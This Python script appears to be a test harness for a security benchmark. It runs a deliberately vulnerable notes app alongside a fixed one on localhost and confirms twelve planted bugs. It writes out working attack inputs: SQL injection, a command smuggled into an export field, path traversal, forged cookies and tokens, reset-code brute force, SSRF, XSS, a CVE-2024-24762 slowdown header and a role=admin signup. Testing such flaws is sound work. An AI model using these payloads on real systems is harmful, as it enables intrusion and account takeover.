"""Prove the 12 planted bugs work on notes-a and are refused on notes-b.

Both apps run at the same time on 127.0.0.1 with throwaway data, and only get
harmless payloads. Each app needs its own environment, because notes-a pins an
old package:
    .venv-notes/Scripts/python.exe scripts/check_notes_bugs.py
"""

import argparse
from concurrent.futures import ThreadPoolExecutor
from email import message_from_bytes
import hashlib
import hmac
from http.server import BaseHTTPRequestHandler, HTTPServer
import os
from pathlib import Path
import re
import socket
import subprocess
import sys
import tempfile
import threading
import time

import httpx

from check_notes_app import PASSWORD, Browser

ROOT = Path(__file__).resolve().parent.parent
WRONG_CODES = 25
CVE_SLASHES = 36  # the cost doubles with every 2 more


class App:
    """One running notes app, plus the log lines of its checks."""

    def __init__(self, target: Path, python: Path, vulnerable: bool) -> None:
        self.target, self.python, self.vulnerable = target, python, vulnerable
        self.lines: list[str] = []
        self.failures = 0

    def check(self, label: str, ok: bool, detail: str = "") -> None:
        self.failures += not ok
        self.lines.append(f"{'PASS' if ok else 'FAIL'} {label}{f' ({detail})' if detail else ''}")

    def bug(self, name: str, worked: bool, refused: bool, detail: str = "") -> None:
        """On notes-a the attack must work. On notes-b it must be actively refused."""
        ok = worked if self.vulnerable else refused and not worked
        state = "works" if worked else "refused" if refused else "unclear"
        self.check(f"{name}: attack {state}", ok, detail)

    def start(self, folder: Path) -> subprocess.Popen:
        with socket.socket() as probe:
            probe.bind(("127.0.0.1", 0))
            port = probe.getsockname()[1]
        self.base, self.data = f"http://127.0.0.1:{port}", folder
        env = {**os.environ, "DATA_DIR": str(folder), "PORT": str(port), "COOKIE_HTTPS_ONLY": "0",
               "SECRET_KEY": "", "WEBHOOK_HOSTS": "hooks.example.com", "PYTHONDONTWRITEBYTECODE": "1"}
        with open(folder / "server.log", "w", encoding="utf-8") as log:
            server = subprocess.Popen([self.python, "main.py"], cwd=self.target, env=env, stdout=log, stderr=log)
        for _ in range(100):
            try:
                httpx.get(self.base + "/login", trust_env=False)
                break
            except httpx.TransportError:
                time.sleep(0.2)
        return server


def new_note(user: Browser, title: str, body: str = "") -> str:
    return user.post("/notes", {"title": title, "body": body}).headers["location"]


def reset_code(app: App, user: Browser, email: str) -> str:
    outbox = app.data / "outbox"
    old = set(outbox.iterdir())
    user.post("/forgot", {"email": email})
    for _ in range(100):
        fresh = set(outbox.iterdir()) - old
        if fresh:
            time.sleep(0.1)
            text = message_from_bytes(fresh.pop().read_bytes()).get_payload()
            return re.search(r"code is (\d+)", text).group(1)
        time.sleep(0.1)
    raise RuntimeError("no reset mail")


def check_features(app: App, ann: Browser, bob: Browser) -> None:
    login = {"email": "ann@example.com", "password": PASSWORD}
    ann.post("/logout")
    app.check("logout", ann.get("/notes").status_code == 303)
    app.check("wrong password refused", ann.post("/login", {**login, "password": "x"}).status_code == 401)
    response = ann.post("/login", {**login, "next": "//example.com"})
    app.check("login, outside redirect ignored", response.headers.get("location") == "/notes")
    ann.refresh()

    note = new_note(ann, "Plan", "milk")
    new_note(ann, "Other")
    ann.post(note, {"title": "Plan v2", "body": "milk"})
    app.check("note create, read, update", "Plan v2" in ann.get(note).text)
    page = ann.get("/notes?q=milk").text
    app.check("search", "Plan v2" in page and "Other" not in page)
    app.check("other user can't read, delete or share", [
        bob.get(note).status_code, bob.post(note + "/delete").status_code,
        bob.post(note + "/share").status_code] == [404] * 3)
    app.check("missing form token refused", ann.http.post(note, data={"title": "x"}).status_code == 403)
    app.check("other origin refused",
              ann.post(note, {"title": "x"}, headers={"Origin": "https://example.com"}).status_code == 403)

    ann.post(note + "/share")
    link = re.search(r"/s/\w+", ann.get(note).text).group(0)
    shared = httpx.get(app.base + link, trust_env=False)
    ann.post(note + "/unshare")
    app.check("share and unshare", "milk" in shared.text and ann.get(link).status_code == 404)

    content = bytes(range(256))
    ann.post(note + "/files", files={"upload": ("data.bin", content)})
    path = re.search(r"/files/\d+", ann.get(note).text).group(0)
    app.check("file round trip", ann.get(path).content == content)
    app.check("other user can't download it", bob.get(path).status_code == 404)
    app.check("upload named ../evil.txt refused",
              ann.post(note + "/files", files={"upload": ("../evil.txt", b"x")}).status_code == 400)

    kinds = {"json": b"[", "txt": b"", **({"zip": b""} if app.vulnerable else {})}
    for kind, start in kinds.items():
        saved = ann.get(ann.post("/export", {"format": kind}).headers["location"])
        app.check(f"export as {kind}", saved.status_code == 200 and len(saved.content) > 10
                  and saved.content.startswith(start))
    app.check("webhook page", ann.get("/webhooks").status_code == 200)


def check_bugs(app: App, ann: Browser, bob: Browser, literal: str, listener: HTTPServer) -> None:
    anonymous = httpx.Client(base_url=app.base, trust_env=False, timeout=60)
    ann_id = "1"

    bob_note = new_note(bob, "bob-private-note")
    page = ann.http.get("/notes", params={"q": "zzz') OR owner_id != 0 --"})
    app.bug("NV1 sql_injection", "bob-private-note" in page.text,
            page.status_code == 200 and "No notes found" in page.text, "search for another user's note")

    status = ann.post(bob_note, {"title": "changed by ann"}).status_code
    changed = "changed by ann" in bob.get(bob_note).text
    app.bug("NV2 broken_access_control", changed, status == 404 and not changed, f"status {status}")
    app.check("NV2 reading it is still refused", ann.get(bob_note).status_code == 404)

    before = len(listener.hits)
    url = f"http://127.0.0.1:{listener.server_port}/{app.target.name}"
    status = ann.post("/webhooks/test", {"url": url}).status_code
    app.bug("NV3 ssrf", f"/{app.target.name}" in listener.hits[before:], status == 400, f"status {status}")

    status = ann.post("/export", {"format": "zip&echo proof>proof.txt"}).status_code
    proof = app.data / "exports" / ann_id / "proof.txt"
    app.bug("NV4 code_injection", proof.is_file(), status == 422, f"status {status}")

    answers = [ann.get(path) for path in (
        "/export/download?name=..%2F..%2Fnotes.db", "/export/..%2F..%2Fnotes.db", "/export/..%5C..%5Cnotes.db")]
    app.bug("NV5 path_traversal", any(a.content.startswith(b"SQLite format 3") for a in answers),
            all(a.status_code in (400, 404) for a in answers), "download of the app's database file")

    forged = [anonymous.get("/notes", headers={"Cookie": f"notes_session={n}.x.x"}) for n in range(1, 9)]
    app.bug("NV6 insecure_session_or_jwt", any("Log out bob@example.com" in f.text for f in forged),
            all(f.status_code == 303 for f in forged), "made-up cookie, no password")

    session = ann.http.cookies["notes_session"].rsplit(".", 2)[0]
    token = hmac.new(literal.encode(), f"form:{session}".encode(), hashlib.sha256).hexdigest()
    app.bug("NV7 hardcoded_secret", token == ann.token, token != ann.token,
            "form token computed from the key in the source")

    code = reset_code(app, bob, "bob@example.com")
    form = {"email": "bob@example.com", "password": PASSWORD}
    wrong = [f"{(int(code) + n) % 10 ** len(code):0{len(code)}d}" for n in range(1, WRONG_CODES + 1)]
    tries = [anonymous.post("/reset", data={**form, "code": c}, headers={"Origin": app.base}).status_code
             for c in wrong]
    right = anonymous.post("/reset", data={**form, "code": code}, headers={"Origin": app.base}).status_code
    app.bug("NV8 missing_rate_limit", 429 not in tries and right == 303, 429 in tries and right != 303,
            f"{tries.count(400)} wrong codes checked, {tries.count(429)} blocked, right code then gave {right}")

    page = anonymous.get("/admin/users")
    app.bug("NV9 missing_auth", page.status_code == 200 and "ann@example.com" in page.text,
            page.status_code == 303, f"no login, status {page.status_code}")
    app.check("NV9 a normal user is still refused", ann.get("/admin/users").status_code == 403)

    note = new_note(ann, "Shared", '<b id="proof">bold</b>')
    ann.post(note + "/share")
    page = anonymous.get(re.search(r"/s/\w+", ann.get(note).text).group(0))
    inline = "'unsafe-inline'" in page.headers["content-security-policy"]
    app.bug("NV10 xss", '<b id="proof">' in page.text and inline,
            "&lt;b id=" in page.text and not inline, f"inline scripts allowed: {inline}")

    # A short CVE-2024-24762 header: enough to measure, too small to hang the server.
    header = {"Origin": app.base, "Content-Type": 'application/x-www-form-urlencoded; !="' + "\\" * CVE_SLASHES}
    started = time.perf_counter()
    anonymous.post("/login", content=b"a=b", headers=header)
    seconds = time.perf_counter() - started
    app.bug("NV11 vulnerable_dependency", seconds > 0.25, seconds < 0.1, f"one tiny request took {seconds:.2f}s")

    eve = Browser(app.base)
    eve.signup("eve@example.com", role="admin")
    status = eve.get("/admin/users").status_code
    app.bug("NV12 client_trusted_value", status == 200 and 'href="/admin/users"' in eve.get("/notes").text,
            status == 403, f"signed up with role=admin, admin page gave {status}")


def run(app: App, literal: str, listener: HTTPServer) -> None:
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as folder:
        server = app.start(Path(folder))
        try:
            ann, bob = Browser(app.base), Browser(app.base)
            app.check("signup", ann.signup("ann@example.com").status_code == 303
                      and bob.signup("bob@example.com").status_code == 303)
            check_features(app, ann, bob)
            check_bugs(app, ann, bob, literal, listener)
        except Exception as problem:
            app.check(f"finished without an error: {problem!r}", False)
        finally:
            server.terminate()
            server.wait(10)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    folder = "Scripts/python.exe" if os.name == "nt" else "bin/python"
    parser.add_argument("--python-a", type=Path, default=ROOT / ".venv-notes-a" / folder)
    parser.add_argument("--python-b", type=Path, default=ROOT / ".venv-notes" / folder)
    args = parser.parse_args()

    source = (ROOT / "targets/notes-a/core/settings.py").read_text(encoding="utf-8")
    literal = re.search(r'^SECRET_KEY = "(\w+)"', source, re.M).group(1)

    class Hook(BaseHTTPRequestHandler):
        def do_POST(self) -> None:
            self.server.hits.append(self.path)
            self.send_response(204)
            self.end_headers()

        def log_message(self, *_) -> None:
            pass

    listener = HTTPServer(("127.0.0.1", 0), Hook)
    listener.hits = []
    threading.Thread(target=listener.serve_forever, daemon=True).start()
    apps = [App(ROOT / "targets/notes-a", args.python_a, True), App(ROOT / "targets/notes-b", args.python_b, False)]
    try:
        with ThreadPoolExecutor() as pool:
            list(pool.map(lambda app: run(app, literal, listener), apps))
    finally:
        listener.shutdown()
    for app in apps:
        print(f"\n=== {app.target.name} ===", *app.lines, sep="\n")
    failures = sum(app.failures for app in apps)
    print("\nAll checks passed" if not failures else f"\n{failures} checks failed")
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
